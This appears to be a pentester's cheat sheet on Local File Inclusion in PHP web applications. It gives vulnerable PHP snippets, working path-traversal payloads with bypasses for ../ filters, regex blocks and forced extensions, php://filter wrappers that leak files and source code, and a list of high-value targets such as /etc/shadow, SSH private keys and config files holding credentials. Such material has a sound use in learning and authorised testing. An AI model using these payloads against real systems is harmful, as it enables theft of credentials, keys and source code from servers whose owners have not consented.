# LFI — Local File Inclusion

Tags: `#lfi` `#web`

---

## What Is It?

A vulnerability where an application uses unsanitized user input to include local files from the server.

**First step:** identify the vulnerable parameter.

---

## 1. Basic Path Traversal

Vulnerable code:

```php
<?php
  $filename = $_GET['filename'];
  include("/var/www/html" . $filename);
?>
```

Payload:

```
?filename=../../../../etc/passwd
```

The `../` sequences navigate up to the filesystem root to reach the target file.

---

## 2. Bypass — `../` Filter

```php
$filename = str_replace("../", "", $filename);
```

Payload:

```
?filename=....//....//....//etc/passwd
```

After `../` is removed from `....//`, the result is `../` — traversal achieved.

---

## 3. Bypass — Regex Block on Specific File

```php
if (preg_match("/\/etc\/passwd/", $filename) === 1) {
    echo "[!] Access denied";
}
```

Options:

```
# Read other sensitive files
?filename=../../../../etc/shadow
?filename=../../../../etc/hosts

# PHP wrapper (bypasses string match — /etc/passwd doesn't appear in clear)
?filename=php://filter/convert.base64-encode/resource=/etc/passwd
```

Decode the result:
```bash
echo "base64string" | base64 -d
```

---

## 4. Bypass — Forced Extension

```php
include("/var/www/html/" . $filename . ".php");
```

If you send `../../../../etc/passwd`, the server looks for `/etc/passwd.php` → not found.

Payload:

```
?filename=../../../../etc/passwd/.
```

The `/.` tells the OS "current directory of that file", ignoring the `.php` appended.

---

## Payload Cheat Sheet

```
# Basic
?filename=../../../../etc/passwd

# Bypass ../  filter
?filename=....//....//....//etc/passwd

# URL encoding bypass
?filename=..%2F..%2F..%2Fetc%2Fpasswd

# Null byte (PHP < 5.3)
?filename=../../../../etc/passwd%00

# Forced extension bypass
?filename=../../../../etc/passwd/.

# PHP wrapper — bypass regex + read files
?filename=php://filter/convert.base64-encode/resource=/etc/passwd

# Read PHP source code
?filename=php://filter/convert.base64-encode/resource=index.php
```

---

## Interesting Files to Read

```
/etc/passwd               # system users
/etc/shadow               # password hashes (requires root)
/etc/hosts                # internal DNS
/proc/net/tcp             # internally open ports
/var/log/apache2/access.log   # for Log Poisoning → RCE
/var/log/auth.log         # SSH login attempts
~/.ssh/id_rsa             # SSH private key
/var/www/html/config.php  # app credentials
```

---

## Next Steps

- **Log Poisoning** — LFI → RCE via log file contamination
- **PHP Filter Chains** — LFI → RCE without needing log access
